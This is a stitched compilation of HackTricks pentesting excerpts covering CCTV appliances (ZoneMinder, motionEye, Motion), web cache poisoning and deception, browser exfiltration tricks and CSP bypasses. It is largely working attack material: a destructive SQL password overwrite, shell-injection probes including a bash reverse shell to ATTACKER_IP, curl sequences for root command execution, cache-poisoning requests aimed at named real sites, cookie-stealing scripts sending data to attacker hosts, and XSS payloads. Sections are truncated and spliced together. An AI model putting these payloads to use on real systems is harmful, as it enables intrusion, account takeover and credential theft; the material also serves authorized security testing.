
```sql
UPDATE users SET passwd='$2a$10$ZXIvHAEP2ZM.dLXTm6uPHOMVlARXX7cqjbhM6Fn0cANzkCQBWpMrS' WHERE username='Admin';
```

This is a destructive, …

> Source: HackTricks

---

## zbx_session cookie internals

The vulnerable-version workflow documented by the public research computes the cookie as follows: - data JSON: {"sessionid":"<32-hex>","serverCheckResult":true,"serverCheckTime":<unix_ts>} - sign: HMAC-SHA256(key=session_key, data=JSON string of data sorted by keys and compact separators) - Final cookie: Base64(JSON_with_sign) If you recover the corresponding global `session_key` and a still-valid administrative `sessionid`, this format can be used to forge an administrative cookie offline. A different frontend version or invalidated session may require a different structure.

> Source: HackTricks

---

## Post-foothold: sniffing internal creds with `tcpdump` capabilities

On Linux CCTV appliances, low-privileged shells sometimes inherit useful **file capabilities** instead of sudo. Check for capture primitives:

```bash
getcap -r / 2>/dev/null
```

If **`tcpdump`** has **`cap_net_raw`** (or **`cap_net_admin,cap_net_raw`**), capture local traffic even as a non-root user:

```bash
timeout 120 tcpdump -i any -w /tmp/capture.pcap
```

This is especially valuable when: - loopback / bridge services are doing **cleartext internal auth** - Docker bridges expose custom management channels - **`/proc`** is mounted with **`hidepid`**, reducing normal process visibility Review the pcap in Wireshark and prioritise: - **Conversations** - **Protocol Hierarchy** - **Follow TCP Stream** on local / container management ports

> Source: HackTricks

---

## Quick triage

When a target exposes a **CCTV / NVR web stack**, look for combinations such as: - **ZoneMinder** under paths like **`/zm/`** - **motionEye** on **`127.0.0.1:8765`** - **Motion webcontrol** on **`127.0.0.1:7999`** - RTSP / video side services such as **8554**, **1935**, or local image streams After host access, the most interesting files are commonly: - **`/etc/motioneye/motioneye.conf`** - **`/etc/motioneye/*.conf`** - ZoneMinder web sources / config revealing the DB name, tables, and auth model

> Source: HackTricks

---

## ZoneMinder

ZoneMinder is an open-source video-surveillance platform; its source tree is useful for mapping routes, database access, authentication, and version-specific behavior during an authorized review.

> Source: HackTricks

---

## Default credentials and versioning

ZoneMinder is commonly worth checking for: - **default credentials** such as **`admin:admin`** - exposed version information in the UI - local source code / package version to map to known auth-only bugs

> Source: HackTricks

---

## Turning app SQLi into OS access

ZoneMinder user dumps are high-value because they often contain **reusable operator credentials**. - Identify the hash type first (for example **bcrypt** / **`$2y$`**). - Crack only the extracted application users. - Test reuse against **SSH**, **`su`**, SMB, VPN, or other operator-facing services. Example bcrypt cracking flow:

```bash
hashcat zm.hashes /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt --user -m 3200
```

> Source: HackTricks

---

## motionEye / Motion

… motionEye is a web frontend for the Motion daemon. Review both projects because a value validated or signed by motionEye can later be written to Motion configuration and consumed under Motion's own parsing and hook semantics.

> Source: HackTricks

---

## Filename-to-shell command injection

In vulnerable motionEye / Motion setups, fields such as **`image_file_name`** or **`picture_filename`** are written into Motion configuration and later propagated into shell-executed hooks such as **`on_picture_save ... %f`**. If the saved filename contains shell substitution like **`$(...)`**, the shell expands it before the hook runs. Probe payloads:

```text
$(id) $(ping -c 1 ATTACKER_IP) $(bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1')
```

If the Motion process or hook executes as **root**, this becomes **root RCE**.

> Source: HackTricks

---

## Stored SHA1 hash accepted as a login secret

If you can read **`@admin_password`** from motionEye config, do not assume you must crack it first. Some motionEye builds store:

```text
@admin_password = sha1(real_password)
```

and then accept request signatures computed using the stored hash-derived secret. In practice, this means the stored **SHA1** may itself be usable as the **login secret** for the admin UI.

> Source: HackTricks

---

## Unauthenticated localhost Motion webcontrol

If Motion webcontrol is reachable and unauthenticated, test it directly:

```bash
curl -s http://127.0.0.1:7999/
```

If advanced parameters are exposed (for example **`webcontrol_parms 2`**), you may be able to set **filename-related** options even when direct **`on_*`** hooks are protected. Minimal exploitation sequence:

```bash
curl -s "http://127.0.0.1:7999/1/config/set?picture_output=on" curl -s "http://127.0.0.1:7999/1/config/set?picture_filename=%24(touch%20/tmp/pwned)" curl -s "http://127.0.0.1:7999/1/config/set?emulate_motion=on"
```

Why this works: - Motion saves a file using the attacker-controlled filename. - The file path is later inserted as **`%f`** into **`on_picture_save`**. - The hook is executed through a shell, so **`$(...)`** runs first.

> Source: HackTricks

---

## Abusing Hop-by-Hop Headers

**This is a summary of the post** [**https://nathandavison.com/blog/abusing-http-hop-by-hop-request-headers**](https://nathandavison.com/blog/abusing-http-hop-by-hop-request-headers) Hop-by-hop fields apply only to one transport connection and must not be forwarded by a proxy. In HTTP/1.1, `Connection` names any additional fields that the recipient must consume and remove before forwarding. Current RFC 9110 defines `Connection`, `Keep-Alive`, `Proxy-Authenticate`, `Proxy-Authorization`, `TE`, `Trailer`, `Transfer-Encoding`, and `Upgrade` as hop-by-hop fields. HTTP/2 and HTTP/3 prohibit connection-specific fields, except the narrowly defined `TE: trailers` case.

> Source: HackTricks

---

## Abusing Hop-by-Hop Headers

Security problems arise when front-end and back-end components disagree about which fields were removed or which component was responsible for a control. For example, `Connection: X-Forwarded-For` can cause one proxy to strip an authentication-relevant field before the request reaches a later component.

> Source: HackTricks

---

## Testing for Hop-by-Hop Header Handling

The handling of hop-by-hop headers can be tested by observing changes in server responses when specific headers are marked as hop-by-hop. Tools and scripts can automate this process, identifying how proxies manage these headers and potentially uncovering misconfigurations or proxy behaviors. Abusing hop-by-hop headers can lead to various security implications. Below are a couple of examples demonstrating how these headers can be manipulated for potential attacks:

> Source: HackTricks

---

## Request Interception

Map the complete transaction state machine—cart, checkout session, payment-provider redirect, webhook/callback, order fulfillment, refund, and cancellation—and intercept every request in an authorized test account. The application must derive the paid amount, currency, order, and final status from trusted server-side state, not browser-controlled values. - **Success**: This parameter often indicates the status of the transaction. - **Referrer**: It might point to the source from where the request originated. - **Callback**: This is typically used for redirecting the user after a transaction is completed.

> Source: HackTricks

---

## Session Hijacking

1. **Session tokens**: Check whether checkout and payment tokens are unpredictable, short-lived, single-use, and bound to the correct user, cart, amount, and environment. Test replay and cross-account substitution only with engagement-owned accounts.

> Source: HackTricks

---

## Stale Pricing State and Checkout State-Machine Abuse

A checkout can be vulnerable even when the client never submits a price. The backend may create a derived pricing object (discount, quote, promotion result, shipping selection, or checkout session) for **cart state A**, accept a later transition to **cart state B**, and then reuse the state-A pricing context. If checkout trusts only the cart/session identifier instead of rebuilding or validating all dependent pricing data, the server itself can calculate an attacker-beneficial total. Test the workflow as a sequence of state transitions, not as isolated requests. The core probe is to create valid pricing state, mutate the cart through an accepted application action, and request checkout again without editing any explicit `price` field:

```text
record product -> cart -> checkout baseline trigger quote/discount/promotion calculation return to cart and intercept one state transition change its state-controlling value and forward it request checkout again with the same cart/session compare the new server-generated pricing and payable amount
```

Repeat this around quantity changes, item replacement/removal, coupons, bundles, shipping methods, subscription options, and promotion …

> Source: HackTricks

---

## Cache Deception

The goal of Cache Deception is to make clients **load resources that are going to be saved by the cache with their sensitive information**. First of all note that **extensions** such as `.css`, `.js`, `.png` etc are usually **configured** to be **saved** in the **cache.** Therefore, if you access `www.example.com/profile.php/nonexistent.js` the cache will probably store the response because it sees the `.js` **extension**. But, if the **application** is **replaying** with the **sensitive** user contents stored in _www.example.com/profile.php_, you can **steal** those contents from other users. Other things to test: - _www.example.com/profile.php/.js_ - _www.example.com/profile.php/.css_ - _www.example.com/profile.php/test.js_ - _www.example.com/profile.php/../test.js_ - _www.example.com/profile.php/%2e%2e/test.js_ - _Use lesser known extensions such as_ `.avif` Another very clear example can be found in this write-up: [https://hackerone.com/reports/593712](https://hackerone.com/reports/593712).\ In the example, it is explained that if you load a non-existent page like _http://www.example.com/home.php/non-existent.css_ the content of _http://www.example.com/home.php_ (**with the …

> Source: HackTricks

---

## SameSite=Lax delivery constraints in WCD campaigns

When the victim must seed the cache from an attacker-controlled site, remember that **default `SameSite=Lax` cookies are usually not sent on cross-site subresource requests** such as **`<img>`**, **`<script>`**, or XHR/fetch. Therefore, a payload like the following often primes the cache with an **unauthenticated** response only:

```html
<img src="https://target.com/?cacheBuster=1">
```

To seed the cache with the victim's authenticated HTML, use a **top-level navigation** primitive instead, because `SameSite=Lax` still allows cookies on cross-site navigations such as links and many GET redirects:

```html
<meta http-equiv="refresh" content="0; url=https://target.com/?cacheBuster=1"> If not redirected, <a href="https://target.com/?cacheBuster=1">open target</a>.
```

Practical checklist: - First confirm that the **subresource** version does **not** include cookies. - Then switch to a **top-level navigation** and verify that the cacheable response now contains victim-only data. - Re-request the exact cache-buster URL from a clean context and confirm the secret is returned from cache. This turns a noisy, random WCD into a **targeted account-takeover primitive** whenever the cached HTML …

> Source: HackTricks

---

## Discovery: Caching error codes

If you are thinking that the response is being stored in a cache, you could try to **send requests with a bad header**, which should be responded to with a **status code 400**. Then try to access the request normally and if the **response is a 400 status code**, you know it's vulnerable (and you could even perform a DoS). You can find more options in: However, note that **sometimes these kinds of status codes aren't cached** so this test could not be reliable.

> Source: HackTricks

---

## Discovery: Check HTTP headers

Usually, when a response was **stored in the cache** there will be a **header indicating so**, you can check which headers you should pay attention to in this post: [**HTTP Cache headers**](../../network-services-pentesting/pentesting-web/special-http-headers.md#cache-headers).

> Source: HackTricks

---

## Elicit a harmful response from the back-end server

With the parameter/header identified check how it is being **sanitised** and **where** is it **getting reflected** or affecting the response from the header. Can you abuse it anyway (perform an XSS or load a JS code controlled by you? perform a DoS?...)

> Source: HackTricks

---

## Cloudflare host-header casing mismatch

- Cloudflare normalized the `Host` header for cache keys but forwarded the raw casing to origins. Sending `Host: TaRgEt.CoM` triggered alternate behavior in origin routing/templating while still populating the canonical lowercase cache bucket.

```http
GET / HTTP/1.1 Host: TaRgEt.CoM
```

- Enumerate CDN tenants by replaying mixed-case hosts (and other normalized headers) and diff the cached response versus the origin response to uncover shared-platform cache poisonings.

> Source: HackTricks

---

## GitHub repository DoS via `Content-Type` + `PURGE`

- Anonymous traffic was keyed only on path, while the backend entered an error state when it saw an unexpected `Content-Type`. That error response was cacheable for every unauthenticated user of a repo. - GitHub also (accidentally) honored the `PURGE` verb, letting the attacker flush a healthy entry and force caches to pull the poisoned variant on demand:

```bash
curl -H "Content-Type: invalid-value" https://github.com/user/repo curl -X PURGE https://github.com/user/repo
```

- Always compare authenticated vs anonymous cache keys, fuzz rarely keyed headers such as `Content-Type`, and probe for exposed cache-maintenance verbs to automate re-poisoning.

> Source: HackTricks

---

## GitLab static DoS via `X-HTTP-Method-Override`

- GitLab served static bundles from Google Cloud Storage, which honors `X-HTTP-Method-Override`. Overriding GET to HEAD returned a cacheable `200 OK` with `Content-Length: 0`, and the edge cache ignored the HTTP method when generating the key.

```http
GET /static/app.js HTTP/1.1 Host: gitlab.com X-HTTP-Method-Override: HEAD
```

- A single request replaced the JS bundle with an empty body for every GET, effectively DoSing the UI. Always test method overrides (`X-HTTP-Method-Override`, `X-Method-Override`, etc.) against static assets and confirm whether the cache varies on method.

> Source: HackTricks

---

## HackerOne global redirect via `X-Forwarded-Host`

- The origin templated redirects and canonical URLs with `X-Forwarded-Host`, but the cache key only used the `Host` header, so a single response poisoned every visitor to `/`. - Poison with:

```http
GET / HTTP/1.1 Host: hackerone.com X-Forwarded-Host: evil.com
```

- Immediately re-request `/` without the spoofed header; if the redirect persists you have a global host-spoofing primitive that often upgrades reflected redirects/Open Graph links into stored issues.

> Source: HackTricks

---

## HackerOne static asset loop via `X-Forwarded-Scheme`

- Rails’ Rack middleware trusted `X-Forwarded-Scheme` to decide whether to enforce HTTPS. Spoofing `http` against `/static/logo.png` triggered a cacheable 301 so all users subsequently received redirects (or loops) instead of the asset:

```http
GET /static/logo.png HTTP/1.1 Host: hackerone.com X-Forwarded-Scheme: http
```

- Combine scheme spoofing with host spoofing when possible to craft irreversible redirects for highly visible resources.

> Source: HackTricks

---

## JS asset redirect → stored XSS chain

- Private programs often host shared JS such as `/assets/main.js` across dozens of subdomains. If `X-Forwarded-Host` influences redirect logic for those assets but is unkeyed, the cached response becomes a 301 to attacker JS, yielding stored XSS everywhere the asset is imported.

```http
GET /assets/main.js HTTP/1.1 Host: target.com X-Forwarded-Host: attacker.com
```

- Map which hosts reuse the same asset path so you can prove multi-subdomain compromise.

> Source: HackTricks

---

## Red Hat Open Graph meta poisoning

- Injecting `X-Forwarded-Host` inside Open Graph tags turned a reflected HTML injection into a stored XSS once the CDN cached the page. Use a harmless cache buster during testing to avoid harming production users:

```http
GET /en?dontpoisoneveryone=1 HTTP/1.1 Host: www.redhat.com X-Forwarded-Host: a."?><script>alert(1)</script>
```

- Social media scrapers consume cached Open Graph tags, so a single poisoned entry distributes the payload far beyond direct visitors.

> Source: HackTricks

---

## Shopify cross-host persistence loops

- Multi-layer caches sometimes require multiple identical hits before committing a new object. Shopify reused the same cache across numerous localized hosts, so persistence meant impact on many properties. - Use short automation loops to repeatedly reseed:

```python
import requests, time for i in range(100): requests.get("https://shop.shopify.com/endpoint", headers={"X-Forwarded-Host": "attacker.com"}) time.sleep(0.1) print("attacker.com" in requests.get("https://shop.shopify.com/endpoint").text)
```

- After a `hit` response, crawl other hosts/assets that share the same cache namespace to demonstrate cross-domain blast radius.

> Source: HackTricks

---

## Get the response cached

Once you have **identified** the **page** that can be abused, which **parameter**/**header** to use and **how** to **abuse** it, you need to get the page cached. Depending on the resource you are trying to get in the cache this could take some time, you might need to be trying for several seconds. The header **`X-Cache`** in the response could be very useful as it may have the value **`miss`** when the request wasn't cached and the value **`hit`** when it is cached.\ The header **`Cache-Control`** is also interesting to know if a resource is being cached and when will be the next time the resource will be cached again: `Cache-Control: public, max-age=1800` Another interesting header is **`Vary`**. This header is often used to **indicate additional headers** that are treated as **part of the cache key** even if they are normally unkeyed. Therefore, if the user knows the `User-Agent` of the victim he is targeting, he can poison the cache for the users using that specific `User-Agent`. One more header related to the cache is **`Age`**. It defines the times in seconds the object has been in the proxy cache. When caching a request, be **careful with the headers you use** because some …

> Source: HackTricks

---

## Automated testing for Web Cache Poisoning

The [Web Cache Vulnerability Scanner](https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner) can be used to automatically test for web cache poisoning. It supports many different techniques and is highly customizable. Example usage: `wcvs -u example.com`

> Source: HackTricks

---

## Cache poisoning through CDNs

In **[this writeup](https://nokline.github.io/bugbounty/2024/02/04/ChatGPT-ATO.html)** it's explained the following simple scenario: - The CDN will cache anything under `/share/` - The CDN will not decode or normalize `%2F..%2F`; therefore, it can be used as **path traversal to reach other sensitive locations that will be cached**, such as `https://chat.openai.com/share/%2F..%2Fapi/auth/session?cachebuster=123`. - The web server WILL decode and normalize `%2F..%2F`, and will respond with `/api/auth/session`, which **contains the auth token**.

> Source: HackTricks

---

## Cache poisoning with path traversal to steal API key <a href="#using-multiple-headers-to-exploit-web-cache-poisoning-vulnerabilities" id="using-multiple-headers-to-exploit-web-cache-poisoning-vulnerabilities"></a>

[**This writeup explains**](https://nokline.github.io/bugbounty/2024/02/04/ChatGPT-ATO.html) how it was possible to steal an OpenAI API key with an URL like `https://chat.openai.com/share/%2F..%2Fapi/auth/session?cachebuster=123` because anything matching `/share/*` will be cached without Cloudflare normalising the URL, which was done when the request reached the web server. This is also explained better in:

> Source: HackTricks

---

## Easiest example

A header like `X-Forwarded-For` is being reflected in the response unsanitized.\ You can send a basic XSS payload and poison the cache so everybody that accesses the page will be XSSed:

```html
GET /en?region=uk HTTP/1.1 Host: innocent-website.com X-Forwarded-Host: a."><script>alert(1)</script>"
```

_Note that this will poison a request to `/en?region=uk` not to `/en`_

> Source: HackTricks

---

## Exploiting with a limited `Vary` header

If you found that the **`X-Host`** header is being used as **domain name to load a JS resource** but the **`Vary`** header in the response is indicating **`User-Agent`**. Then, you need to find a way to exfiltrate the User-Agent of the victim and poison the cache using that user agent:

```html
GET / HTTP/1.1 Host: vulnerable.net User-Agent: THE SPECIAL USER-AGENT OF THE VICTIM X-Host: attacker.com
```

> Source: HackTricks

---

## Sitecore pre‑auth HTML cache poisoning (unsafe XAML Ajax reflection)

A Sitecore‑specific pattern enables unauthenticated writes to the HtmlCache by abusing pre‑auth XAML handlers and AjaxScriptManager reflection. When the `Sitecore.Shell.Xaml.WebControl` handler is reached, an `xmlcontrol:GlobalHeader` (derived from `Sitecore.Web.UI.WebControl`) is available and the following reflective call is allowed:

```http
POST /-/xaml/Sitecore.Shell.Xaml.WebControl Content-Type: application/x-www-form-urlencoded __PARAMETERS=AddToCache("key","<html>…payload…</html>")&__SOURCE=ctl00_ctl00_ctl05_ctl03&__ISEVENT=1
```

This writes arbitrary HTML under an attacker‑chosen cache key, enabling precise poisoning once cache keys are known. For full details (cache key construction, ItemService enumeration and a chained post‑auth deserialization RCE):

> Source: HackTricks

---

## Using multiple headers to exploit web cache poisoning vulnerabilities <a href="#using-multiple-headers-to-exploit-web-cache-poisoning-vulnerabilities" id="using-multiple-headers-to-exploit-web-cache-poisoning-vulnerabilities"></a>

Sometimes you will need to **exploit several unkeyed inputs** to be able to abuse a cache. For example, you may find an **Open redirect** if you set `X-Forwarded-Host` to a domain controlled by you and `X-Forwarded-Scheme` to `http`.**If** the **server** is **forwarding** all the **HTTP** requests **to HTTPS** and using the header `X-Forwarded-Scheme` as the domain name for the redirect. You can control where the page is pointed by the redirect.

```html
GET /resources/js/tracking.js HTTP/1.1 Host: acc11fe01f16f89c80556c2b0056002e.web-security-academy.net X-Forwarded-Host: ac8e1f8f1fb1f8cb80586c1d01d500d3.web-security-academy.net/ X-Forwarded-Scheme: http
```

> Source: HackTricks

---

## Using web cache poisoning to exploit cookie-handling vulnerabilities

Cookies could also be reflected on the response of a page. If you can abuse it to cause a XSS for example, you could be able to exploit XSS in several clients that load the malicious cache response.

```html
GET / HTTP/1.1 Host: vulnerable.com Cookie: session=VftzO7ZtiBj5zNLRAuFpXpSQLjS4lBmU; fehost=asd"%2balert(1)%2b"
```

Note that if the vulnerable cookie is very used by the users, regular requests will be cleaning the cache.

> Source: HackTricks

---

## and Storage Buckets

Cloudflare previously cached 403 responses. Attempting to access S3 or Azure Storage Blobs with incorrect Authorization headers would result in a 403 response that got cached. Although Cloudflare has stopped caching 403 responses, this behavior might still be present in other proxy services.

> Source: HackTricks

---

## Apache Traffic Server ([CVE-2021-27577](https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2021-27577))

ATS forwarded the fragment inside the URL without stripping it and generated the cache key only using the host, path and query (ignoring the fragment). So the request `/#/../?r=javascript:alert(1)` was sent to the backend as `/#/../?r=javascript:alert(1)` and the cache key didn't have the payload inside of it, only host, path and query.

> Source: HackTricks

---

## Illegal Header Fields

HTTP field names use the `token` grammar. Headers containing characters outside that grammar should be rejected, but intermediaries and origins do not always parse them consistently. One disclosed Akamai behavior forwarded invalid header names and cached a resulting `400` response when `Cache-Control` was absent; a header containing an illegal character such as `\` could therefore produce a cacheable error.

> Source: HackTricks

---

## Injecting Keyed Parameters

Caches often include specific GET parameters in the cache key. For instance, Fastly's Varnish cached the `size` parameter in requests. However, if a URL-encoded version of the parameter (e.g., `siz%65`) was also sent with an erroneous value, the cache key would be constructed using the correct `size` parameter. Yet, the backend would process the value in the URL-encoded parameter. URL-encoding the second `size` parameter led to its omission by the cache but its utilization by the backend. Assigning a value of 0 to this parameter resulted in a cacheable 400 Bad Request error.

> Source: HackTricks

---

## User Agent Rules

Some developers block requests with user-agents matching those of high-traffic tools like FFUF or Nuclei to manage server load. Ironically, this approach can introduce vulnerabilities such as cache poisoning and DoS.

> Source: HackTricks

---

## [CapSolver](https://www.capsolver.com/?utm_source=google&utm_medium=ads&utm_campaign=scraping&utm_term=hacktricks&utm_content=captchabypass)

**CapSolver** is one example of a commercial API and browser-extension service that claims support for reCAPTCHA, DataDome, AWS CAPTCHA, GeeTest, and Cloudflare Turnstile. Its client options include extensions for [Chrome](https://chromewebstore.google.com/detail/captcha-solver-auto-captc/pgojnojmmhpofjgdmaebadhbocahppod) and [Firefox](https://addons.mozilla.org/firefox/addon/capsolver-captcha-solver/). Treat any external solver as a data processor: test only accounts and challenges covered by the engagement, and do not send sensitive screenshots, tokens, or production user data without approval.

> Source: HackTricks

---

## CredentialsContainer

The credential popup sends a DNS request to the iconURL without being restricted by the page. It only works in a secure context (HTTPS) or on localhost.

```javascript
navigator.credentials.store( new FederatedCredential({ id:"satoki", name:"satoki", provider:"https:"+your_data+"example.com", iconURL:"https:"+your_data+"example.com" }) )
```

> Source: HackTricks

---

## DNS Prefetch

To load pages faster, browsers are going to pre-resolve hostnames into IP addresses and cache them for later usage.\ You can indicate a browser to pre-resolve a hostname with: `<link rel="dns-prefetch" href="something.com">` You could abuse this behaviour to **exfiltrate sensitive information via DNS requests**:

```javascript
var sessionid = document.cookie.split("=")[1] + "." var body = document.getElementsByTagName("body")[0] body.innerHTML = body.innerHTML + '<link rel="dns-prefetch" href="//' + sessionid + 'attacker.ch">'
```

Another way:

```javascript
const linkEl = document.createElement("link") linkEl.rel = "prefetch" linkEl.href = urlWithYourPreciousData document.head.appendChild(linkEl)
```

In order to avoid this from happening the server can send the HTTP header:

```
X-DNS-Prefetch-Control: off
```

> [!TIP] > Apparently, this technique doesn't work in headless browsers (bots)

> Source: HackTricks

---

## Location

You could just update the location to send to the attacker's server the secret information:

```javascript
var sessionid = document.cookie.split("=")[1] + "." document.location = "https://attacker.com/?" + sessionid
```

> Source: HackTricks

---

## Meta tag

You could redirect by injecting a meta tag (this is just a redirect, this won't leak content)

```html
<meta http-equiv="refresh" content="1; http://attacker.com" />
```

> Source: HackTricks

---

## WebRTC

On several pages you can read that **WebRTC doesn't check the `connect-src` policy** of the CSP. Actually you can _leak_ informations using a _DNS request_. Check out this code:

```javascript
;(async () => { p = new RTCPeerConnection({ iceServers: [{ urls: "stun:LEAK.dnsbin" }] }) p.createDataChannel("") p.setLocalDescription(await p.createOffer()) })()
```

Another option:

```javascript
var pc = new RTCPeerConnection({ "iceServers":[ {"urls":[ "turn:74.125.140.127:19305?transport=udp" ],"username":"_all_your_data_belongs_to_us", "credential":"." }] }); pc.createOffer().then((sdp)=>pc.setLocalDescription(sdp);
```

> Source: HackTricks

---

## 'unsafe-inline'

```yaml
Content-Security-Policy: script-src https://google.com 'unsafe-inline';
```

Working payload: `"/><script>alert(1);</script>`

> Source: HackTricks

---

## 'unsafe-inline'; img-src \*; via XSS

```
default-src 'self' 'unsafe-inline'; img-src *;
```

`'unsafe-inline'` means that you can execute any script inside the code (XSS can execute code) and `img-src *` means that you can use in the webpage any image from any resource. You can bypass this CSP by exfiltrating the data via images (in this occasion the XSS abuses a CSRF where a page accessible by the bot contains an SQLi, and extract the flag via an image):

```javascript
<script> fetch('http://x-oracle-v0.nn9ed.ka0labs.org/admin/search/x%27%20union%20select%20flag%20from%20challenge%23').then(_=>_.text()).then(_=>new Image().src='http://PLAYER_SERVER/?'+_) </script>
```

From: [https://github.com/ka0labs/ctf-writeups/tree/master/2019/nn9ed/x-oracle](https://github.com/ka0labs/ctf-writeups/tree/master/2019/nn9ed/x-oracle) You could also abuse this configuration to **load javascript code inserted inside an image**. If for example, the page allows loading images from Twitter. You could **craft** an **special image**, **upload** it to Twitter and abuse the "**unsafe-inline**" to **execute** a JS code (as a regular XSS) that will **load** the **image**, **extract** the **JS** from it and **execute** **it**: …

> Source: HackTricks

---

## AngularJS and whitelisted domain

```
Content-Security-Policy: script-src 'self' ajax.googleapis.com; object-src 'none' ;report-uri /Report-parsing-url;
```

A CSP policy that whitelists domains for script loading in an Angular JS application can be bypassed through the invocation of callback functions and certain vulnerable classes. Further information on this technique can be found in a detailed guide available on this [git repository](https://github.com/cure53/XSSChallengeWiki/wiki/H5SC-Minichallenge-3:-%22Sh*t,-it's-CSP!%22). Working payloads:

```html
<script src=//ajax.googleapis.com/ajax/services/feed/find?v=1.0%26callback=alert%26context=1337></script> ng-app"ng-csp ng-click=$event.view.alert(1337)><script src=//ajax.googleapis.com/ajax/libs/angularjs/1.0.8/angular.js></script> <script src="https://www.googleapis.com/customsearch/v1?callback=alert(1)">
```

Other JSONP arbitrary execution endpoints can be found in [**here**](https://github.com/zigoo0/JSONBee/blob/master/jsonp.txt) (some of them were deleted or fixed)

> Source: HackTricks

---

## AngularJS events

A specific policy known as Content Security Policy (CSP) may restrict JavaScript events. Nonetheless, AngularJS introduces custom events as an alternative. Within an event, AngularJS provides a unique object `$event`, referencing the native browser event object. This `$event` object can be exploited to circumvent the CSP. Notably, in Chrome, the `$event/event` object possesses a `path` attribute, holding an object array implicated in the event's execution chain, with the `window` object invariably positioned at the end. This structure is pivotal for sandbox escape tactics. By directing this array to the `orderBy` filter, it's possible to iterate over it, harnessing the terminal element (the `window` object) to trigger a global function like `alert()`. The demonstrated code snippet below elucidates this process:

```xml
<input%20id=x%20ng-focus=$event.path|orderBy:%27(z=alert)(document.cookie)%27>#x ?search=<input id=x ng-focus=$event.path|orderBy:'(z=alert)(document.cookie)'>#x
```

This snippet highlights the usage of the `ng-focus` directive to trigger the event, employing `$event.path|orderBy` to manipulate the `path` array, and leveraging the `window` object to execute the …

> Source: HackTricks

---

## Bypass via RPO (Relative Path Overwrite) <a href="#bypass-via-rpo-relative-path-overwrite" id="bypass-via-rpo-relative-path-overwrite"></a>

In addition to the aforementioned redirection to bypass path restrictions, there is another technique called Relative Path Overwrite (RPO) that can be used on some servers. For example, if CSP allows the path `https://example.com/scripts/react/`, it can be bypassed as follows:

```html
<script src="https://example.com/scripts/react/..%2fangular%2fangular.js"></script>
```

The browser will ultimately load `https://example.com/scripts/angular/angular.js`. This works because for the browser, you are loading a file named `..%2fangular%2fangular.js` located under `https://example.com/scripts/react/`, which is compliant with CSP. ∑, they will decode it, effectively requesting `https://example.com/scripts/react/../angular/angular.js`, which is equivalent to `https://example.com/scripts/angular/angular.js`. By **exploiting this inconsistency in URL interpretation between the browser and the server, the path rules can be bypassed**. The solution is to not treat `%2f` as `/` on the server-side, ensuring consistent interpretation between the browser and the server to avoid this issue. Online Example:[ …

> Source: HackTricks

---

## Bypass via Redirection

What happens when CSP encounters server-side redirection? If the redirection leads to a different origin that is not allowed, it will still fail. However, according to the description in [CSP spec 4.2.2.3. Paths and Redirects](https://www.w3.org/TR/CSP2/#source-list-paths-and-redirects), if the redirection leads to a different path, it can bypass the original restrictions. Here's an example:

```html
<!DOCTYPE html> <html> <head> <meta http-equiv="Content-Security-Policy" content="script-src http://localhost:5555 https://www.google.com/a/b/c/d" /> </head> <body> <script src="https://https://www.google.com/test"></script> <script src="https://https://www.google.com/a/test"></script> <script src="http://localhost:5555/301"></script> </body> </html>
```

If CSP is set to `https://www.google.com/a/b/c/d`, since the path is considered, both `/test` and `/a/test` scripts will be blocked by CSP. However, the final `http://localhost:5555/301` will be **redirected on the server-side to `https://www.google.com/complete/search?client=chrome&q=123&jsonp=alert(1)//`**. Since it is a redirection, the **path is not considered**, and the **script can be loaded**, thus bypassing the path …

> Source: HackTricks

---

## CSP bypass by restricting CSP

In [**this CTF writeup**](https://github.com/google/google-ctf/tree/main/2023/quals/web-biohazard/solution), CSP is bypassed by injecting inside an allowed iframe a more restrictive CSP that disallowed to load a specific JS file that, then, via **prototype pollution** or **dom clobbering** allowed to **abuse a different script to load an arbitrary script**. You can **restrict a CSP of an Iframe** with the **`csp`** attribute:

```html
<iframe src="https://biohazard-web.2023.ctfcompetition.com/view/[bio_id]" csp="script-src https://biohazard-web.2023.ctfcompetition.com/static/closure-library/ https://biohazard-web.2023.ctfcompetition.com/static/sanitizer.js https://biohazard-web.2023.ctfcompetition.com/static/main.js 'unsafe-inline' 'unsafe-eval'"></iframe>
```

In [**this CTF writeup**](https://github.com/aszx87410/ctf-writeups/issues/48), it was possible via **HTML injection** to **restrict** more a **CSP** so a script preventing CSTI was disabled and therefore the **vulnerability became exploitable.**\ CSP can be made more restrictive using **HTML meta tags** and inline scripts can disabled **removing** the **entry** allowing their **nonce** and **enable specific inline script via …

> Source: HackTricks

---

## File Upload + 'self'

```yaml
Content-Security-Policy: script-src 'self'; object-src 'none' ;
```

If you can upload a JS file you can bypass this CSP: Working payload:

```html
"/>'><script src="/uploads/picture.png.js"></script>
```

However, it's highly probable that the server is **validating the uploaded file** and will only allow you to **upload determined type of files**. Moreover, even if you could upload a **JS code inside** a file using an extension accepted by the server (like: _script.png_) this won't be enough because some servers like apache server **select MIME type of the file based on the extension** and browsers like Chrome will **reject to execute Javascript** code inside something that should be an image. "Hopefully", there are mistakes. For example, from a CTF I learnt that **Apache doesn't know** the _**.wave**_ extension, therefore it doesn't serve it with a **MIME type like audio/\***. From here, if you find a XSS and a file upload, and you manage to find a **misinterpreted extension**, you could try to upload a file with that extension and the Content of the script. Or, if the server is checking the correct format of the uploaded file, create a polyglot ([some polyglot examples …

> Source: HackTricks

---

## JS exfiltration with Content-Security-Policy-Report-Only

If you can manage to make the server responds with the header **`Content-Security-Policy-Report-Only`** with a **value controlled by you** (maybe because of a CRLF), you could make it point your server and if you **wraps** the **JS content** you want to exfiltrate with **`<script>`** and because highly probable `unsafe-inline` isn't allowed by the CSP, this will **trigger a CSP error** and part of the script (containing the sensitive info) will be sent to the server from `Content-Security-Policy-Report-Only`. For an example [**check this CTF writeup**](https://github.com/maple3142/My-CTF-Challenges/tree/master/TSJ%20CTF%202022/Nim%20Notes).

> Source: HackTricks

---

## Lack of object-src and default-src

> [!CAUTION] > **It looks like this is not longer working**

```yaml
Content-Security-Policy: script-src 'self' ;
```

Working payloads:

```html
<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object> ">'><object type="application/x-shockwave-flash" data='https: //ajax.googleapis.com/ajax/libs/yui/2.8.0 r4/build/charts/assets/charts.swf?allowedDomain=\"})))}catch(e) {alert(1337)}//'> <param name="AllowScriptAccess" value="always"></object>
```

> Source: HackTricks

---

## Leaking Information with CSP and Iframe

